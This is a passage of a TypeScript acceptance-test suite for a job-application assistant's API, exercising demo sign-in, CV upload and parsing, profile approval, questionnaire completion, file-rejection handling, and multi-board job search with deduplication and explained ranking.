// The acceptance criteria of the build (master prompt, section 6, criteria 1 to 5), one `describe`
// per criterion, exercised across the slices at the API level: real routes through `app.inject`,
// the real job runner, the real CV parser, and the fixture feeds and sample employer on loopback.
//
// Every candidate here went through onboarding the way a person does (`onboardCandidate`, or the
// routes themselves in criterion 1): the CV in storage is the real fixture file, the profile is what
// the parser read. Each test that changes anything uses its own candidate.
import { createHash, randomBytes } from 'node:crypto';

import { ACCOUNT_DELETE_CONFIRMATION, PORTAL_IDS, ROUTE_LIST, routes } from '@jaa/contracts';
import type {
  AccountExport,
  AnswerList,
  Application,
  ApplicationDetail,
  AutoRun,
  Counters,
  Handoff,
  JobDetail,
  JobKind,
  Me,
  PortalList,
  PreferencesDocument,
  ProfileRevision,
  ProfileState,
  QuestionnaireStatus,
  Receipt,
  ResolvedAnswer,
  Resume,
  ResumeExtraction,
  ResumeList,
  RunEventPage,
  SearchResultsPage,
  SearchRun,
  SuggestedTitles,
} from '@jaa/contracts';
import type { AppContext, JobHandler, SubmitCheckpoint } from '@jaa/core';
import {
  addGrant,
  applicationIdempotencyKey,
  AUTH_BINDING_COOKIE,
  AUTO_RUN_CONSENT,
  checkCapability,
  createApplicationReconcileHandler,
  createApplicationSubmitHandler,
  providerEnvironmentFromConfig,
  refreshSourceBoard,
  seedDemoData,
} from '@jaa/core';
import {
  createTestContext,
  createUser,
  onboardCandidate,
  runJobsUntilIdle,
  runOneJob,
  signInAs,
  STANDARD_ANSWERS,
  STANDARD_PREFERENCES,
} from '@jaa/core/testing';
import type { OnboardCandidateOptions, SignedIn, TestContext } from '@jaa/core/testing';
import {
  applicationAttempts,
  applications,
  autoRuns,
  candidateProfiles,
  canonicalJobs,
  consentReceipts,
  cvAssets,
  jobs,
  profileRevisions,
  providerGrants,
  providerReceipts,
  searchPreferences,
  users,
  verifiedAnswers,
} from '@jaa/db';
import { CV_FIXTURES, INJECTION_TEXT, makeOversizedPdf, readCvFixture } from '@jaa/fixtures/cv';
import type { CvFixtureName } from '@jaa/fixtures/cv';
import { ConfigError, cvObjectPrefix, loadConfig } from '@jaa/platform';
import { createProviderRegistry, noWaitSleep } from '@jaa/providers';
import { and, asc, eq, inArray } from 'drizzle-orm';
import type { FastifyInstance, LightMyRequestResponse } from 'fastify';
import { afterAll, afterEach, beforeAll, beforeEach, describe, expect, it, vi } from 'vitest';

import { buildApp } from '../src/index';
import { jobOfPosting } from './discovery-support';
import {
  bearer,
  BUILD_SHA,
  concretePath,
  errorOf,
  EXTENSION_ORIGIN,
  EXTENSION_REDIRECT,
  multipartFile,
  withConfig,
} from './support';

// Each test onboards its own candidates through the real parser process: give a loaded machine room.
vi.setConfig({ testTimeout: 60_000, hookTimeout: 120_000 });

const TENANT = 'acme-demo';
const MINUTE = 60_000;
const HOUR = 60 * MINUTE;
const PIPELINE: readonly JobKind[] = ['application.submit', 'application.reconcile'];
const SAMPLE_POSTINGS = ['1001', '1002', '1003', '1004', '1006', '1007', '1008', '1009'] as const;

interface Candidate extends SignedIn {
  cvId: string;
}

let t: TestContext;
let ctx: AppContext;
let app: FastifyInstance;
let sampleBoardId: string;
let keyCounter = 0;
/** Canonical job ids of the sample employer postings, by source id (`se-1002`, ...). */
const jobIds = new Map<string, string>();
/** Where the next run of the submit worker "crashes" (once): the queue-restart cases. */
let crashAt: SubmitCheckpoint | null = null;

const handlers: Partial<Record<JobKind, JobHandler>> = {
  'application.submit': createApplicationSubmitHandler({
    // `timeout_after_accept` holds the employer's answer open: keep the wait short.
    submitTimeoutMs: 400,
    checkpoint: (stage) => {
      if (stage !== crashAt) return;
      crashAt = null;
      throw new Error('simulated worker crash');
    },
  }),
  'application.reconcile': createApplicationReconcileHandler({ reconcileTimeoutMs: 3_000 }),
};

function employer() {
  return t.servers.sampleEmployer.control;
}

function idempotencyKey(): string {
  keyCounter += 1;
  return `acceptance-key-${String(keyCounter).padStart(6, '0')}`;
}

function get(user: Pick<SignedIn, 'accessToken'>, url: string): Promise<LightMyRequestResponse> {
  return app.inject({ method: 'GET', url, headers: bearer(user.accessToken) });
}

function send(
  user: Pick<SignedIn, 'accessToken'>,
  method: 'POST' | 'PUT' | 'DELETE',
  url: string,
  payload?: unknown,
  key?: string,
): Promise<LightMyRequestResponse> {
  return app.inject({
    method,
    url,
    headers: { ...bearer(user.accessToken), ...(key === undefined ? {} : { 'idempotency-key': key }) },
    ...(payload === undefined ? {} : { payload: payload as object }),
  });
}

async function ok<T>(
  response: LightMyRequestResponse | Promise<LightMyRequestResponse>,
  status = 200,
): Promise<T> {
  const settled = await response;
  expect(settled.statusCode, settled.body).toBe(status);
  return settled.json<T>();
}

function upload(
  user: Pick<SignedIn, 'accessToken'>,
  filename: string,
  bytes: Uint8Array,
  type: string,
  target: FastifyInstance = app,
): Promise<LightMyRequestResponse> {
  const file = multipartFile('file', filename, bytes, type);
  return target.inject({
    method: 'POST',
    url: routes.resumeUpload.path,
    headers: { ...bearer(user.accessToken), ...file.headers },
    payload: file.payload,
  });
}

function uploadFixture(
  user: Pick<SignedIn, 'accessToken'>,
  name: CvFixtureName,
): Promise<LightMyRequestResponse> {
  return upload(user, name, readCvFixture(name), CV_FIXTURES[name].mediaType);
}

/** A candidate who finished onboarding through the real pipeline, signed in. */
async function newCandidate(options: OnboardCandidateOptions = {}): Promise<Candidate> {
  const user = await createUser(ctx);
  const onboarded = await onboardCandidate(ctx, user.userId, options);
  expect(onboarded.questionnaire.complete).toBe(true);
  return { ...(await signInAs(ctx, user.subject)), cvId: onboarded.cvAssetId };
}

function jobId(sourceJobId: string): string {
  const id = jobIds.get(sourceJobId);
  if (id === undefined) throw new Error(`posting ${sourceJobId} was not ingested`);
  return id;
}

async function refreshSampleBoard(): Promise<void> {
  expect((await refreshSourceBoard(ctx, sampleBoardId)).status).toBe('ok');
}

async function createApplicationFor(user: SignedIn, job: string): Promise<Application> {
  return ok<Application>(send(user, 'POST', routes.applicationCreate.path, { jobId: job }, idempotencyKey()));
}

async function prepare(user: SignedIn, applicationId: string): Promise<ApplicationDetail> {
  return ok<ApplicationDetail>(send(user, 'POST', `/v1/applications/${applicationId}/draft`, {}));
}

/** An application to one sample posting with a prepared draft; returns its id. */
async function prepared(user: SignedIn, sourceJobId: string, expected = 'draft_ready'): Promise<string> {
  const { id } = await createApplicationFor(user, jobId(sourceJobId));
  expect((await prepare(user, id)).status).toBe(expected);
  return id;
}

async function detail(user: SignedIn, applicationId: string): Promise<ApplicationDetail> {
  return ok<ApplicationDetail>(get(user, `/v1/applications/${applicationId}`));
}

async function statusOf(user: SignedIn, applicationId: string): Promise<[string, string | null]> {
  const application = await detail(user, applicationId);
  return [application.status, application.statusReason];
}

function answerTo(application: ApplicationDetail, questionId: string): ResolvedAnswer {
  const found = application.draft?.answers.find((item) => item.questionId === questionId);
  if (found === undefined) throw new Error(`no answer for ${questionId}`);
  return found;
}

function openQuestions(application: ApplicationDetail): { id: string; reason: string }[] {
  return (application.draft?.answers ?? []).flatMap((item) =>
    item.status === 'needs_review' ? [{ id: item.questionId, reason: item.reason }] : [],
  );
}

function startBody(user: Candidate, applicationIds: string[], overrides: Record<string, unknown> = {}) {
  return {
    applicationIds,
    cvAssetId: user.cvId,
    perRunCap: 5,
    perDayCap: 10,
    expiresAt: new Date(ctx.clock.now().getTime() + 6 * HOUR).toISOString(),
    consent: { textVersion: AUTO_RUN_CONSENT.textVersion, acknowledged: true },
    ...overrides,
  };
}

function startRun(
  user: Candidate,
  applicationIds: string[],
  overrides: Record<string, unknown> = {},
): Promise<LightMyRequestResponse> {
  return send(
    user,
    'POST',
    routes.autoRunStart.path,
    startBody(user, applicationIds, overrides),
    idempotencyKey(),
  );
}

async function started(user: Candidate, applicationIds: string[], overrides = {}): Promise<AutoRun> {
  return ok<AutoRun>(startRun(user, applicationIds, overrides), 201);
}

async function runOf(user: SignedIn, runId: string): Promise<AutoRun> {
  return ok<AutoRun>(get(user, `/v1/auto-runs/${runId}`));
}

async function runEventTypes(user: SignedIn, runId: string): Promise<string[]> {
  const page = await ok<RunEventPage>(get(user, `/v1/auto-runs/${runId}/events?limit=100`));
  return page.items.map((event) => event.type);
}

function attemptsOf(applicationId: string) {
  return ctx.db
    .select()
    .from(applicationAttempts)
    .where(eq(applicationAttempts.applicationId, applicationId))
    .orderBy(asc(applicationAttempts.attemptNo));
}

function receiptsOf(applicationId: string) {
  return ctx.db.select().from(providerReceipts).where(eq(providerReceipts.applicationId, applicationId));
}

/** How often the employer accepted an application of this candidate for this posting. */
function acceptedFor(user: SignedIn, sourceJobId: string): number {
  const key = applicationIdempotencyKey(
    { userId: user.userId, canonicalJobId: jobId(sourceJobId) },
    { provider: 'sample_employer', tenant: TENANT, sourceJobId },
  );
  return employer().stats().acceptedByKey[key] ?? 0;
}

function pipelineJobs() {
  return ctx.db
    .select()
    .from(jobs)
    .where(and(inArray(jobs.kind, [...PIPELINE]), eq(jobs.status, 'queued')))
    .orderBy(asc(jobs.runAt));
}

function runDue(): Promise<number> {
  return runJobsUntilIdle(ctx, { kinds: PIPELINE, handlers });
}

/** Runs the pipeline until nothing is left, moving the clock to each scheduled retry. */
async function drain(budgetMs = 3 * HOUR): Promise<void> {
  let left = budgetMs;
  for (let round = 0; round < 200; round += 1) {
    await runDue();
    const [next] = await pipelineJobs();
    if (next === undefined) return;
    const wait = next.runAt.getTime() - ctx.clock.now().getTime();
    if (wait > left) return;
    if (wait > 0) {
      t.clock.advance(wait);
      left -= wait;
    }
  }
  throw new Error('drain: the queue never went idle');
}

async function setGrant(capability: 'submit' | 'reconcile', revoked: boolean): Promise<void> {
  await ctx.db
    .update(providerGrants)
    .set({ revokedAt: revoked ? ctx.clock.now() : null })
    .where(
      and(
        eq(providerGrants.provider, 'sample_employer'),
        eq(providerGrants.tenant, TENANT),
        eq(providerGrants.capability, capability),
      ),
    );
}

async function startSearch(user: SignedIn, body: Record<string, unknown> = {}): Promise<SearchRun> {
  const queued = await ok<SearchRun>(
    send(user, 'POST', routes.searchStart.path, body, idempotencyKey()),
    202,
  );
  expect(queued.status).toBe('queued');
  await runJobsUntilIdle(ctx, { kinds: ['search.execute'] });
  return ok<SearchRun>(get(user, `/v1/searches/${queued.id}`));
}

async function resultsOf(user: SignedIn, runId: string, query = ''): Promise<SearchResultsPage['items']> {
  const page = await ok<SearchResultsPage>(get(user, `/v1/searches/${runId}/results?limit=100${query}`));
  expect(page.nextCursor).toBeNull();
  return page.items;
}

function externalRequests(): { feeds: number; employerPosts: number; employerReads: number } {
  const stats = employer().stats();
  return {
    feeds: t.servers.feeds.control.requestLog().length,
    employerPosts: stats.totalPosts,
    employerReads: stats.listings + stats.formReads + stats.lookups,
  };
}

beforeAll(async () => {
  t = await createTestContext();
  const long = 90 * 24 * 3600;
  const high = { max: 100_000, windowSeconds: 60 };
  ctx = withConfig(
    {
      ...t.ctx,
      // Every bundled adapter, the sample employer included; pauses between retries are not waited out.
      providers: createProviderRegistry(t.ctx.providerEnvironment, {
        feeds: { sleep: noWaitSleep },
        sampleEmployer: { sleep: noWaitSleep },
      }),
    },
    {
      features: { submissionsEnabled: true },
      rateLimits: { general: high, auth: high, uploads: high, searchStarts: high },
      // Tests move the clock by hours: the sessions must outlive that.
      auth: { accessTokenTtlSeconds: long, refreshTokenTtlSeconds: long, sessionTtlSeconds: long },
    },
  );
  app = buildApp(ctx, { build: BUILD_SHA });
  const board = t.seeded.boards[`sample_employer/${TENANT}`];
  if (board === undefined) throw new Error('the sample employer board is not seeded');
  sampleBoardId = board;
  await refreshSampleBoard();
  for (const id of SAMPLE_POSTINGS) {
    const found = await jobOfPosting(ctx, { provider: 'sample_employer', tenant: TENANT, id: `se-${id}` });
    if (found === null) throw new Error(`se-${id} was not ingested`);
    jobIds.set(`se-${id}`, found.job.id);
  }
}, 120_000);

afterAll(async () => {
  await app.close();
  await t.close();
});

// ---------------------------------------------------------------------------------------------
describe('criterion 1: sign in to a demo account, upload a CV, review and confirm', () => {
  let asha: { accessToken: string; userId: string };
  let pdfId = '';

  it('signs in as a seeded demo candidate through the sign-in page', async () => {
    const verifier = randomBytes(32).toString('base64url');
    const state = randomBytes(18).toString('base64url');
    const query = new URLSearchParams({
      redirect_uri: EXTENSION_REDIRECT,
      state,
      code_challenge: createHash('sha256').update(verifier).digest('base64url'),
      code_challenge_method: 'S256',
    });
    const page = await app.inject({ method: 'GET', url: `/v1/auth/dev/start?${query.toString()}` });
    expect(page.statusCode, page.body).toBe(200);
    expect(page.body).toContain('demo-candidate-1');
    expect(page.body).not.toMatch(/<script/i);
    const cookie = [page.headers['set-cookie']]
      .flat()
      .find((line) => line?.startsWith(`${AUTH_BINDING_COOKIE}=`));
    const binding = /^[^=]+=([^;]*)/.exec(cookie ?? '')?.[1] ?? '';
    const transaction = /name="state" value="([^"]+)"/.exec(page.body)?.[1] ?? '';

    const posted = await app.inject({
      method: 'POST',
      url: '/v1/auth/dev/callback',
      headers: {
        'content-type': 'application/x-www-form-urlencoded',
        origin: ctx.config.server.publicApiOrigin,
      },
      cookies: { [AUTH_BINDING_COOKIE]: binding },
      payload: new URLSearchParams({ state: transaction, subject: 'demo-candidate-1' }).toString(),
    });
    expect(posted.statusCode, posted.body).toBe(303);
    const handoff = new URL(String(posted.headers.location));
    expect(`${handoff.origin}${handoff.pathname}`).toBe(EXTENSION_REDIRECT);
    expect(handoff.searchParams.get('state')).toBe(state);

    const tokens = await ok<{ accessToken: string; user: { id: string; email: string } }>(
      app.inject({
        method: 'POST',
        url: routes.authRedeem.path,
        headers: { origin: EXTENSION_ORIGIN },
        payload: { code: handoff.searchParams.get('code'), codeVerifier: verifier },
      }),
    );
    expect(tokens.user.email).toBe('asha.verma@example.com');
    asha = { accessToken: tokens.accessToken, userId: tokens.user.id };

    const me = await ok<Me>(get(asha, routes.me.path));
    expect(me.user).toMatchObject({ email: 'asha.verma@example.com', displayName: 'Asha Verma' });
    // A fresh account: nothing uploaded, nothing approved, nothing answered.
    expect(me.onboarding).toEqual({
      hasParsedCv: false,
      activeCvId: null,
      hasApprovedProfile: false,
      questionnaireComplete: false,
      complete: false,
    });
  });

  it('uploads the synthetic PDF and DOCX and shows what was read, with the evidence for it', async () => {
    const pdf = await ok<Resume>(uploadFixture(asha, 'asha-verma-single-column.pdf'), 202);
    expect(pdf).toMatchObject({ type: 'pdf', status: 'quarantined', isActive: false });
    const docx = await ok<Resume>(uploadFixture(asha, 'asha-verma.docx'), 202);
    expect(docx).toMatchObject({ type: 'docx', versionNo: 2 });
    pdfId = pdf.id;

    // The background worker scans and parses both (isolated parser process).
    expect(await runJobsUntilIdle(ctx, { kinds: ['cv.process'] })).toBe(2);

    for (const [id, pages] of [
      [pdf.id, 2],
      [docx.id, null],
    ] as const) {
      const resume = await ok<Resume>(get(asha, `/v1/resumes/${id}`));
      expect(resume).toMatchObject({ status: 'parsed', statusReason: null });
      if (pages !== null) expect(resume.pageCount).toBe(pages);
      expect(resume.actionable.canReplace).toBe(true);

      const extraction = await ok<ResumeExtraction>(get(asha, `/v1/resumes/${id}/extraction`));
      expect(extraction.proposalStatus).toBe('pending');
      const { contact, roles, skills } = extraction.data;
      // Every extracted value points at the line of the CV it was read from.
      for (const field of [contact.fullName, contact.email, contact.phone]) {
        expect(field.origin).toBe('extracted');
        expect(field.confirmed).toBe(false);
        expect(field.evidence.length).toBeGreaterThan(0);
        expect(field.evidence[0]).toMatchObject({ cvAssetId: id });
        expect(field.evidence[0]?.text).toContain(String(field.value));
      }
      expect(contact.fullName.value).toBe('Asha Verma');
      expect(contact.email.value).toBe('asha.verma@example.com');
      expect(contact.phone.value).toBe('+91 98765 43210');
      expect(roles.map((role) => role.title)).toEqual(
        expect.arrayContaining(['Network Engineer', 'IT Support Engineer']),
      );
      expect(roles.every((role) => role.evidence.length > 0)).toBe(true);
      expect(skills.map((skill) => skill.skillId)).toEqual(expect.arrayContaining(['fortinet', 'crestron']));
      expect(extraction.data.experience.suggestedTotalMonths).toBeGreaterThan(80);
    }

    // A parsed CV is a proposal: the profile itself is still empty until the candidate takes it.
    const state = await ok<ProfileState>(get(asha, routes.profileGet.path));
    expect(state).toMatchObject({ draft: null, approved: null, activeCvId: null });
    expect(state.pendingProposals.map((proposal) => proposal.resumeId).sort()).toEqual(
      [pdf.id, docx.id].sort(),
    );
  });

  it('lets the candidate correct an extracted value and approve the profile', async () => {
    const state = await ok<ProfileState>(get(asha, routes.profileGet.path));
    const proposal = state.pendingProposals.find((item) => item.resumeId === pdfId);
    if (proposal === undefined) throw new Error('no proposal for the PDF');
    const draft = await ok<ProfileRevision>(
      send(asha, 'POST', `/v1/profile/proposals/${proposal.extractionId}/apply`, {
        takeFields: [
          'contact.fullName',
          'contact.email',
          'contact.phone',
          'contact.location',
          'headline',
          'summary',
        ],
        addNewItems: true,
      }),
    );
    expect(draft.status).toBe('draft');
    expect(draft.data.headline.origin).toBe('extracted');

    // The correction: a headline the candidate typed replaces what the parser read.
    const edited = structuredClone(draft.data);
    edited.headline = { ...edited.headline, value: 'Senior Network and IT Support Engineer' };
    const saved = await ok<ProfileRevision>(
      send(asha, 'PUT', routes.profileSaveDraft.path, { data: edited, expectedVersion: draft.version }),
    );
    expect(saved.data.headline).toMatchObject({
      value: 'Senior Network and IT Support Engineer',
      origin: 'user',
    });
    // Untouched values keep their evidence.
    expect(saved.data.contact.fullName).toMatchObject({ value: 'Asha Verma', origin: 'extracted' });
    expect(saved.data.contact.fullName.evidence.length).toBeGreaterThan(0);
    // A stale editor cannot overwrite the correction.
    const stale = await send(asha, 'PUT', routes.profileSaveDraft.path, {
      data: draft.data,
      expectedVersion: draft.version,
    });
    expect(errorOf(stale).code).toBe('version_conflict');

    const months = saved.data.experience.suggestedTotalMonths;
    const approved = await ok<ProfileRevision>(
      send(asha, 'POST', routes.profileApprove.path, {
        expectedVersion: saved.version,
        confirmedTotalMonths: months,
      }),
    );
    expect(approved.status).toBe('approved');
    expect(approved.data.headline.value).toBe('Senior Network and IT Support Engineer');
    expect(approved.data.contact.fullName.confirmed).toBe(true);

    expect(await ok<{ activeCvId: string }>(send(asha, 'POST', `/v1/resumes/${pdfId}/select`))).toEqual({
      activeCvId: pdfId,
    });
    const me = await ok<Me>(get(asha, routes.me.path));
    expect(me.onboarding).toMatchObject({
      hasParsedCv: true,
      activeCvId: pdfId,
      hasApprovedProfile: true,
      questionnaireComplete: false,
      complete: false,
    });
  });

  it('confirms the answers and chooses target roles or the CV suggestions', async () => {
    // Nothing is pre-answered: the questionnaire lists what is still open.
    const open = await ok<QuestionnaireStatus>(get(asha, routes.questionnaireGet.path));
    expect(open.complete).toBe(false);
    const refused = await send(asha, 'POST', routes.questionnaireComplete.path);
    expect(errorOf(refused).code).toBe('onboarding_incomplete');

    // The CV suggests titles, each with the reason it is suggested.
    const suggested = await ok<SuggestedTitles>(get(asha, routes.profileSuggestedTitles.path));
    expect(suggested.titles.map((item) => item.title)).toEqual(
      expect.arrayContaining(['Network Engineer', 'IT Support Engineer']),
    );
    expect(suggested.titles.every((item) => item.reason.length > 0)).toBe(true);

    // Choice A: no explicit titles, use the CV suggestions.
    const withSuggestions = await ok<PreferencesDocument>(
      send(asha, 'PUT', routes.preferencesPut.path, {
        data: { ...STANDARD_PREFERENCES, targetTitles: [], useSuggestedTitles: true },
        expectedVersion: null,
      }),
    );
    expect(withSuggestions.version).toBe(1);
    const titlesItem = (status: QuestionnaireStatus) =>
      status.items.find((item) => item.id === 'target_titles');
    expect(
      titlesItem(await ok<QuestionnaireStatus>(get(asha, routes.questionnaireGet.path)))?.satisfied,
    ).toBe(true);

    // Neither titles nor suggestions leaves the question open.
    const neither = await ok<PreferencesDocument>(
      send(asha, 'PUT', routes.preferencesPut.path, {
        data: { ...STANDARD_PREFERENCES, targetTitles: [], useSuggestedTitles: false },
        expectedVersion: 1,
      }),
    );
    expect(
      titlesItem(await ok<QuestionnaireStatus>(get(asha, routes.questionnaireGet.path)))?.satisfied,
    ).toBe(false);

    // Choice B: the candidate's own target roles.
    const explicit = await ok<PreferencesDocument>(
      send(asha, 'PUT', routes.preferencesPut.path, {
        data: { ...STANDARD_PREFERENCES, useSuggestedTitles: false },
        expectedVersion: neither.version,
      }),
    );
    expect(explicit.data.targetTitles).toEqual(['IT Support Engineer', 'Network Engineer']);

    for (const answer of STANDARD_ANSWERS) await ok(send(asha, 'PUT', routes.answerPut.path, answer));
    const answers = await ok<AnswerList>(get(asha, routes.answersList.path));
    // The total experience was confirmed with the profile approval, not typed again.
    expect(answers.items.map((item) => item.key)).toEqual(
      expect.arrayContaining(['experience.total', 'compensation.expected', 'relocation', 'notice_period']),
    );
    const current = answers.items.find((item) => item.key === 'compensation.current');
    expect(current).toMatchObject({ state: 'prefer_not_to_say', value: null });

    const done = await ok<QuestionnaireStatus>(send(asha, 'POST', routes.questionnaireComplete.path));
    expect(done.complete).toBe(true);
    expect(done.items.filter((item) => item.required && !item.satisfied)).toEqual([]);
    expect((await ok<Me>(get(asha, routes.me.path))).onboarding.complete).toBe(true);
  });

  it('rejects unrecognised, oversized and corrupt files with an error the candidate can act on', async () => {
    const before = await ok<ResumeList>(get(asha, routes.resumeList.path));

    // Plain text with a .pdf name: decided by the bytes, not the name or the declared type.
    const unrecognised = await uploadFixture(asha, 'not-a-cv.pdf');
    expect(unrecognised.statusCode).toBe(415);
    expect(errorOf(unrecognised).code).toBe('file_unrecognized');
    expect(errorOf(unrecognised).message).toMatch(/PDF|Word|DOCX/i);

    // Larger than the limit (a small limit here, so the test does not allocate 10 MB).
    const maxCvBytes = 64 * 1024;
    const small = buildApp(withConfig(ctx, { limits: { maxCvBytes } }), { build: BUILD_SHA });
    try {
      const oversized = await upload(
        asha,
        'big.pdf',
        makeOversizedPdf(maxCvBytes + 1),
        'application/pdf',
        small,
      );
      expect(oversized.statusCode).toBe(413);
      expect(errorOf(oversized)).toMatchObject({ code: 'file_too_large', details: { maxBytes: maxCvBytes } });
      expect(errorOf(oversized).message.length).toBeGreaterThan(10);
    } finally {
      await small.close();
    }
    // Neither refusal stored anything.
    expect((await ok<ResumeList>(get(asha, routes.resumeList.path))).items).toHaveLength(before.items.length);

    // A truncated PDF passes the type check and is refused by the scan; a locked one needs the candidate.
    const corrupt = await ok<Resume>(uploadFixture(asha, 'corrupt.pdf'), 202);
    const locked = await ok<Resume>(uploadFixture(asha, 'encrypted.pdf'), 202);
    await runJobsUntilIdle(ctx, { kinds: ['cv.process'] });

    const corruptAfter = await ok<Resume>(get(asha, `/v1/resumes/${corrupt.id}`));
    const outcome = `${corruptAfter.status}/${corruptAfter.statusReason ?? ''}`;
    const allowed = [CV_FIXTURES['corrupt.pdf'].expected, ...CV_FIXTURES['corrupt.pdf'].alsoAccepted].map(
      (item) => ('reason' in item ? `${item.status}/${item.reason}` : item.status),
    );
    expect(allowed).toContain(outcome);
    expect(corruptAfter.actionable.message.length).toBeGreaterThan(10);
    expect(corruptAfter.actionable.canReplace).toBe(true);
    expect(errorOf(await get(asha, `/v1/resumes/${corrupt.id}/extraction`)).code).toBe('cv_not_ready');

    const lockedAfter = await ok<Resume>(get(asha, `/v1/resumes/${locked.id}`));
    expect(lockedAfter).toMatchObject({ status: 'needs_manual', statusReason: 'encrypted' });
    expect(lockedAfter.actionable).toMatchObject({ canFinishManually: true, canReplace: true });
    expect(lockedAfter.actionable.message).toMatch(/password/i);

    // The approved profile and the active CV are what they were.
    expect((await ok<Me>(get(asha, routes.me.path))).onboarding).toMatchObject({
      activeCvId: pdfId,
      complete: true,
    });
  });
});

// ---------------------------------------------------------------------------------------------
describe('criterion 2: discovery over the seeded read-only sources', () => {
  let user: Candidate;
  let all: SearchRun;

  beforeAll(async () => {
    user = await newCandidate();
  });

  it('reports a failed source by name and still returns the results of the others', async () => {
    all = await startSearch(user);
    expect(all.status).toBe('partial');
    const offline = t.seeded.boards['lever/umbrella-offline'];
    const failed = all.coverage.filter((board) => board.state !== 'fresh');
    expect(failed).toHaveLength(1);
    expect(failed[0]).toMatchObject({ boardId: offline, state: 'failed', lastSuccessAt: null });
    expect(failed[0]?.errorCode).not.toBeNull();
    expect(all.coverage).toHaveLength(Object.keys(t.seeded.boards).length);
    expect(all.counts.uniqueMatches).toBeGreaterThan(10);

    // The source list shows the same state, per board.
    const sources = await ok<{ boards: { id: string; coverage: { state: string } }[] }>(
      get(user, routes.sourcesList.path),
    );
    expect(sources.boards.find((board) => board.id === offline)?.coverage.state).toBe('failed');
  });

  it('lists each vacancy once, however many boards carry it, and flags a probable duplicate', async () => {
    const items = await resultsOf(user, all.id);
    expect(new Set(items.map((item) => item.job.id)).size).toBe(items.length);

    // REQ-1042 is on the Greenhouse board and at the sample employer; the Network Administrator
    // posting is on two boards with the same apply link. Each is one job with two sources.
    const merged = items.filter((item) => item.aliasCount > 1);
    expect(merged.map((item) => `${item.job.company} / ${item.job.title}`).sort()).toEqual([
      'Acme Networks / Network Engineer',
      'Globex Systems / Network Administrator',
    ]);
    const requisition = merged.find((item) => item.job.title === 'Network Engineer');
    const jobDetail = await ok<JobDetail>(get(user, `/v1/jobs/${requisition?.job.id ?? ''}`));
    expect(jobDetail.sources.map((source) => source.provider).sort()).toEqual([
      'greenhouse',
      'sample_employer',
    ]);

    // Same company and title on two boards, but nothing reliable ties them: shown, flagged, not merged.
    const flagged = items.filter((item) => item.probableDuplicateOf !== null);
    expect(flagged).toHaveLength(1);
    expect(flagged[0]?.match.classification).toBe('needs_review');
    expect(flagged[0]?.probableDuplicateOf).toMatchObject({ company: flagged[0]?.job.company });
    expect(items.some((item) => item.job.id === flagged[0]?.probableDuplicateOf?.id)).toBe(true);

    // Roles that have nothing to do with the candidate are not in the list at all.
    expect(items.map((item) => item.job.title)).not.toEqual(
      expect.arrayContaining(['Accountant', 'Marketing Manager', 'Chef']),
    );
  });

  it('ranks by a score every part of which is explained', async () => {
    const items = await resultsOf(user, all.id);
    const scores = items.map((item) => item.match.score);
    expect(scores).toEqual([...scores].sort((a, b) => b - a));
    for (const item of items) {
      const signals = Object.values(item.match.signals);
      expect(signals.reduce((sum, signal) => sum + signal.weight, 0)).toBe(100);
      expect(signals.every((signal) => signal.explanation.length > 0)).toBe(true);
      // The score is the weighted mean of the signals that are known.
      const known = signals.filter((signal) => signal.known && signal.score !== null);
      const weight = known.reduce((sum, signal) => sum + signal.weight, 0);
      const mean = known.reduce((sum, signal) => sum + signal.weight * (signal.score ?? 0), 0) / weight;
      expect(Math.abs(item.match.score - mean * 100)).toBeLessThan(0.11);
      expect(item.match.reasons.length).toBeGreaterThan(0);
    }
    // Asking again gives the same order.
    expect((await resultsOf(user, all.id)).map((item) => item.job.id)).toEqual(
      items.map((item) => item.job.id),
    );
  });

  it('keeps the counters equal to what the list shows under the same filter', async () => {
    const items = await resultsOf(user, all.id);
    const count = (classification: string) =>
      items.filter((item) => item.match.classification === classification).length;
    const expected = {
      postingsFound: items.reduce((sum, item) => sum + item.aliasCount, 0),
      uniqueMatches: items.length,
      ready: count('ready'),
      needsReview: count('needs_review'),
      excluded: count('excluded'),
    };
    expect(all.counts).toEqual(expected);
    expect(expected.ready + expected.needsReview + expected.excluded).toBe(expected.uniqueMatches);
    // Two vacancies are listed on two boards each: found twice, counted once.
    expect(expected.postingsFound - expected.uniqueMatches).toBe(2);

    const counters = await ok<Counters>(get(user, `/v1/counters?runId=${all.id}`));
    expect(counters.search).toEqual(expected);
    for (const classification of ['ready', 'needs_review'] as const) {
      const filtered = await resultsOf(user, all.id, `&classification=${classification}`);
      expect(filtered).toHaveLength(count(classification));
    }
    // Nothing has been applied to yet.
    expect(counters.applications).toEqual({
      ready: 0,
      needsReview: 0,
      inProgress: 0,
      confirmedSubmitted: 0,
      manuallyReported: 0,
    });
  });

  it('separates Easy / on-site from All', async () => {
    const everything = await resultsOf(user, all.id);
    const external = everything.filter((item) => item.job.route.type !== 'native');
    expect(external.length).toBeGreaterThan(0);

    const easy = await startSearch(user, { routeFilter: 'easy_onsite' });
    expect(easy.params.routeFilter).toBe('easy_onsite');
    const easyItems = await resultsOf(user, easy.id);
    expect(easyItems.every((item) => item.job.route.type === 'native')).toBe(true);
    expect(easyItems).toHaveLength(everything.length - external.length);
    // The Easy run's counters describe the Easy list, not everything that was found.
    expect(easy.counts.uniqueMatches).toBe(easyItems.length);
    expect(easy.counts.ready + easy.counts.needsReview + easy.counts.excluded).toBe(easyItems.length);
    // "All" on the same run shows the rest again, each with the evidence for its route.
    const widened = await resultsOf(user, easy.id, '&route=all');
    expect(widened).toHaveLength(everything.length);
    expect(widened.every((item) => item.job.route.evidence.detail.length > 0)).toBe(true);
    // Only a route verified by an integration can be offered for automatic applications.
    for (const item of widened.filter((entry) => entry.match.autoEligible)) {
      expect(item.job.route.evidence.source).toBe('integration_verified');
    }
  });

  it('follows the role and location controls', async () => {
    const av = await startSearch(user, { titles: ['AV Support Engineer'] });
    expect(av.params).toMatchObject({ titles: ['AV Support Engineer'], titlesSource: 'explicit' });
    const avItems = await resultsOf(user, av.id);
    expect(avItems[0]?.job.title).toMatch(/AV Support/);
    expect(avItems[0]?.match.signals.title.score).toBe(1);
    const defaultItems = await resultsOf(user, all.id);
    expect(defaultItems[0]?.job.title).not.toMatch(/AV Support/);

    const abuDhabi = await startSearch(user, { locations: [{ city: 'Abu Dhabi', country: 'AE' }] });
    expect(abuDhabi.params.locations).toEqual([{ city: 'Abu Dhabi', country: 'AE' }]);
    const located = await resultsOf(user, abuDhabi.id);
    const onTarget = located.filter((item) => item.match.signals.location.score === 1);
    expect(onTarget.length).toBeGreaterThan(0);
    expect(onTarget.every((item) => /Abu Dhabi|Remote/i.test(item.job.locationText ?? ''))).toBe(true);
